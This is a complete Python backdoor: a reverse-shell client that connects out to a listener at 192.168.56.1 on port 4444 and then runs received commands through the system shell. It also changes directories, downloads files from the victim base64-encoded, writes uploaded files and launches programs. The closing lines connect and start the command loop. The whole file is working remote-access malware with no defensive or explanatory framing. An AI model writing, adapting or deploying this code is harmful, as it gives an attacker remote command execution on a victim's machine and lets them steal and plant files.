import os
import socket
import subprocess
import json
import base64

class Backdoor:
    def __init__(self, ip, port):
        self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.connection.connect((ip, port))
        
    def reliable_send(self, data):
        if isinstance(data, bytes):  # Ensure compatibility with byte results
            data = data.decode(errors="ignore")
        json_data = json.dumps(data)
        self.connection.send(json_data.encode())

    def reliable_receive(self):
        json_data = ""
        while True:
            try:
                json_data += self.connection.recv(1024).decode()
                return json.loads(json_data)
            except ValueError:
                continue

    def execute(self, command):
        return subprocess.check_output(command, shell=True).decode()

    def change_directory(self, path):
        os.chdir(path)
        return f"[+] Changed directory to {path}"

    def read_file(self, path):
        with open(path, "rb") as file:
            return base64.b64encode(file.read()).decode()

    def write_file(self, path, content):
        with open(path, "wb") as file:
            file.write(base64.b64decode(content))
            return "[+] Upload successful."

    def run(self):
        while True:
            command = self.reliable_receive()
            try:
                if command[0] == "exit":
                    self.connection.close()
                    exit()
                elif command[0] == "cd" and len(command) > 1:
                    result = self.change_directory(command[1])
                elif command[0] == "download" and len(command) > 1:
                    result = self.read_file(command[1])
                elif command[0] == "upload" and len(command) > 2:
                    result = self.write_file(command[1], command[2])
                elif command[0] == "open":
                    result = self.execute(f"start {command[1]}")
                else:
                    result = self.execute(" ".join(command))
            except Exception:
                result = "[-] Error during execution."

            self.reliable_send(result)

# Example usage
my_backdoor = Backdoor("192.168.56.1", 4444)
my_backdoor.run()